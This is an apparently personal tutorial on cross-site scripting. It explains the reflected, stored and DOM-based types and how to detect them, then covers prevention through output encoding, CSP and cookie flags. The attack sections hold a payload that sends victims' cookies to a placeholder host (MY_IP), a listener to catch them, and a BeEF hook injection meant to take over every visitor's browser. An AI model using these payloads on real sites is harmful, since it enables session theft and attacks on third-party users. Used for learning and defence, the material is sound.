# Website Hacking - Cross Site Scripting (XSS) Vulnerabilities

## Introduction to Cross Site Scripting?

XSS happens when a web application takes user input and outputs it in an HTML page without proper encoding. If I can inject HTML/JavaScript into a page that other users see, their browsers execute my code.

Unlike SQL injection which targets the server, XSS targets other users. My script runs in their browser with their privileges — which means access to their cookies, session tokens, and anything on the page.

Three types:

| Type | How it persists | Who is affected |
|---|---|---|
| Reflected | Doesn't — in URL/request | User who clicks the link |
| Stored | Saved in the database | Anyone who views the page |
| DOM-based | In JavaScript, no server | User who visits the crafted URL |

---

## Discovering Reflected XSS

Reflected XSS is in the URL. The server "reflects" my input back to the page without sanitizing it.

### Finding it

Test input fields and URL parameters with a basic payload:

```
<script>alert(1)</script>
```

If an alert box appears — it's XSS.

Common places to test:
- Search boxes (`?q=`, `?search=`)
- Error messages (`?error=`)
- Any parameter whose value appears on the page

```
https://targetsite.com/search?q=<script>alert(1)</script>
```

### The attack

Share a crafted URL with the victim. When they click it, the script runs in their browser.

```
https://targetsite.com/search?q=<script>document.location='http://MY_IP/steal?c='+document.cookie</script>
```

This sends their cookie to my server. On my machine:

```bash
# Simple cookie catcher
python3 -m http.server 80
# Incoming requests will show in the terminal including the cookie value
```

---

## Discovering Stored XSS

Stored (persistent) XSS is saved in the database and served to anyone who views the affected page — comments sections, profile fields, message boards.

### Finding it

Submit a payload into any field that gets displayed to other users:

```html
<script>alert('XSS')</script>
```

If the alert fires when you or another user views the page — it's stored XSS.

### Why it's more dangerous than reflected

Stored XSS doesn't require tricking the victim into clicking a link. Anyone who visits the page gets hit. On a popular page (news feed, product reviews), this can affect thousands of users automatically.

---

## Exploiting XSS - Hooking Vulnerable Page Visitors To BeEF

With stored XSS on a page that gets traffic, I inject the BeEF hook script instead of a simple alert:

```html
<script src="http://MY_IP:3000/hook.js"></script>
```

Every visitor's browser gets hooked in BeEF. From there I can:
- Steal their session cookies
- Run social engineering attacks (fake login prompts)
- Redirect them to malicious pages
- Fingerprint their browser and system

This is why stored XSS on a high-traffic page is so serious — it's mass exploitation with a single injection.

---

## Preventing XSS Vulnerabilities

### Output encoding

The fix: encode output so `<script>` becomes `&lt;script&gt;` — it displays as text, not HTML.

**PHP:**
```php
// Vulnerable
echo "Hello, " . $_GET['name'];

// Safe
echo "Hello, " . htmlspecialchars($_GET['name'], ENT_QUOTES, 'UTF-8');
```

**JavaScript (DOM XSS):**
```javascript
// Vulnerable
document.getElementById('output').innerHTML = userInput;

// Safe — uses text node, not HTML
document.getElementById('output').textContent = userInput;
```

### Content Security Policy (CSP)

CSP is an HTTP header that tells the browser which sources of scripts are allowed. Even if I inject a `<script>` tag, the browser won't execute it unless the source is whitelisted.

```
Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted.cdn.com
```

This blocks inline scripts and external scripts from untrusted domains.

### HTTPOnly and Secure cookie flags

If cookies have the `HttpOnly` flag, JavaScript can't access them — `document.cookie` returns nothing. This stops XSS from stealing session cookies.

```
Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict
```

`Secure` ensures the cookie only travels over HTTPS. `SameSite=Strict` prevents the cookie from being sent in cross-site requests.

---


_@kayShahbaaz (kayn0x)_
